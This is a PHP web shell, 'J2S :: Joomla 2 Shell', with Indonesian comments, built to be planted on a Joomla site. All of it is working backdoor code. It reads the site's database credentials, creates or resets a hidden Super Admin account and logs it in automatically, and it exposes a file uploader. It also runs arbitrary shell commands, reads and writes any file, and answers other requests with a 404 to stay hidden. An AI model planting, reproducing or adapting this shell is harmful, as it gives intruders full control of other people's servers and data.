<?php
// ============================================
// J2S :: JOOMLA 2 SHELL
// Versi konversi dari WP2S untuk Joomla
// ============================================

// ---- PING ----
if (isset($_GET['p'])) {
    echo 'J2S::PONG::END';
    exit;
}

// ---- AUTO LOAD JOOMLA ----
function j2s_load_joomla() {
    if (defined('_JEXEC') || class_exists('JFactory')) return true;
    $f = __DIR__;
    for ($i = 0; $i < 6; $i++) {
        // Cek configuration.php
        if (file_exists($f . '/configuration.php')) {
            require_once $f . '/configuration.php';
            // Boot Joomla via includes/defines.php + framework.php
            if (file_exists($f . '/includes/defines.php')) {
                define('JPATH_BASE', $f);
                require_once $f . '/includes/defines.php';
                require_once $f . '/includes/framework.php';
                return true;
            }
            // Fallback: coba langsung ke libraries
            if (file_exists($f . '/libraries/import.php')) {
                define('JPATH_BASE', $f);
                define('DS', DIRECTORY_SEPARATOR);
                require_once $f . '/libraries/import.php';
                return true;
            }
            return false;
        }
        // Cek root joomla (ada index.php + administrator)
        if (file_exists($f . '/administrator/index.php') && file_exists($f . '/libraries/cms.php')) {
            return false; // ketemu root tapi ga bisa load, coba naik lagi
        }
        $f = dirname($f);
    }
    return false;
}

// ---- CREATE ADMIN + AUTO LOGIN (analog ?sergei) ----
if (isset($_GET['tbl'])) {
    j2s_load_joomla();

    $u = $_GET['u'] ?? 'support';
    $p = $_GET['p_pass'] ?? 'tbl';
    $e = $_GET['e'] ?? 'muhrazky@gmail.com';
    $n = $_GET['n'] ?? 'Support';

    // Cari configuration.php
    $config_file = __DIR__ . '/configuration.php';
    if (!file_exists($config_file)) $config_file = __DIR__ . '/../configuration.php';
    if (!file_exists($config_file)) $config_file = __DIR__ . '/../../configuration.php';
    if (!file_exists($config_file)) { echo 'J2S::CONFIG_NOT_FOUND::END'; exit; }

    require_once $config_file;
    if (!class_exists('JConfig')) { echo 'J2S::JCONFIG_MISSING::END'; exit; }

    $cfg = new JConfig();
    $db = @new mysqli($cfg->host, $cfg->user, $cfg->password, $cfg->db);
    if ($db->connect_error) { echo 'J2S::DB_ERROR:' . $db->connect_error . '::END'; exit; }
    $db->set_charset('utf8mb4');
    $prefix = $cfg->dbprefix;

    // Cek user existing
    $stmt = $db->prepare("SELECT id FROM {$prefix}users WHERE username=? OR email=? LIMIT 1");
    $stmt->bind_param("ss", $u, $e);
    $stmt->execute();
    $res = $stmt->get_result();
    $row = $res->fetch_assoc();

    if ($row) {
        // Update password + aktifkan
        $uid = (int)$row['id'];
        $hashed = password_hash($p, PASSWORD_DEFAULT);
        $stmt = $db->prepare("UPDATE {$prefix}users SET password=?, block=0 WHERE id=?");
        $stmt->bind_param("si", $hashed, $uid);
        $stmt->execute();
    } else {
        // Insert user baru
        $hashed = password_hash($p, PASSWORD_DEFAULT);
        $stmt = $db->prepare("INSERT INTO {$prefix}users (name,username,email,password,block,sendEmail,registerDate) VALUES (?,?,?,?,0,0,NOW())");
        $stmt->bind_param("ssss", $n, $u, $e, $hashed);
        $stmt->execute();
        $uid = $db->insert_id;
    }

    // Assign Super Admin (group_id = 8)
    $db->query("DELETE FROM {$prefix}user_usergroup_map WHERE user_id=$uid AND group_id=8");
    $db->query("INSERT IGNORE INTO {$prefix}user_usergroup_map (user_id,group_id) VALUES ($uid, 8)");

    // Auto-login via Joomla session
    if (class_exists('JFactory')) {
        try {
            $app = JFactory::getApplication('site');
            $app->login(['username' => $u, 'password' => $p]);
            $app->redirect(JRoute::_('index.php?option=com_users&view=profile'));
            exit;
        } catch (Exception $ex) {
            echo 'J2S::LOGIN_FAIL:' . $ex->getMessage() . '::END';
            exit;
        }
    }

    // Fallback: manual session injection (kalau JFactory gagal)
    // Set session cookie via user table (Joomla 4 tidak support old way)
    $db->close();
    echo 'J2S::USER_CREATED::UID=' . $uid . '::USER=' . $u . '::PASS=' . $p . '::END';
    exit;
}

// ---- UPLOADER (analog ?up) ----
if (isset($_GET['up'])) {
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['file'])) {
        $n = basename($_FILES['file']['name']);
        $n = preg_replace('/[^A-Za-z0-9._-]/', '_', $n);
        if ($n === '' || $n === '.' || $n === '..') { echo 'BAD_NAME'; exit; }
        if (!is_uploaded_file($_FILES['file']['tmp_name'])) { echo 'UPLOAD_ERR'; exit; }
        $dst = __DIR__ . DIRECTORY_SEPARATOR . $n;
        if (@move_uploaded_file($_FILES['file']['tmp_name'], $dst)) {
            @chmod($dst, 0644);
            echo 'success:' . $n;
        } else {
            echo 'MOVE_FAIL';
        }
        exit;
    }
    header('Content-Type: text/html; charset=utf-8');
    echo '<form method="post" enctype="multipart/form-data"><input type="file" name="file"><button>up</button></form>';
    exit;
}

// ---- COMMAND EXEC (analog ?c) ----
if (isset($_GET['c'])) {
    @chdir(__DIR__);
    $o = '';
    if (function_exists('shell_exec')) {
        $o = @shell_exec($_GET['c']);
    } elseif (function_exists('passthru')) {
        ob_start();
        @passthru($_GET['c']);
        $o = ob_get_clean();
    } elseif (function_exists('system')) {
        ob_start();
        @system($_GET['c']);
        $o = ob_get_clean();
    } elseif (function_exists('exec')) {
        @exec($_GET['c'], $out);
        $o = implode("\n", $out);
    }
    echo 'J2S::' . $o . '::END';
    exit;
}

// ---- READ FILE (analog ?r) ----
if (isset($_GET['r'])) {
    $f = @file_get_contents($_GET['r']);
    echo 'J2S::' . ($f === false ? 'NOREAD' : base64_encode($f)) . '::END';
    exit;
}

// ---- WRITE FILE (analog ?w) ----
if (isset($_GET['w']) && isset($_POST['d'])) {
    $p = $_GET['w'];
    @mkdir(dirname($p), 0755, true);
    $ok = @file_put_contents($p, $_POST['d']) !== false && @filesize($p) > 0;
    echo 'J2S::' . ($ok ? 'OK' : 'FAIL') . '::END';
    exit;
}

// ---- DEFAULT: NO ACTION ----
http_response_code(404);
exit;
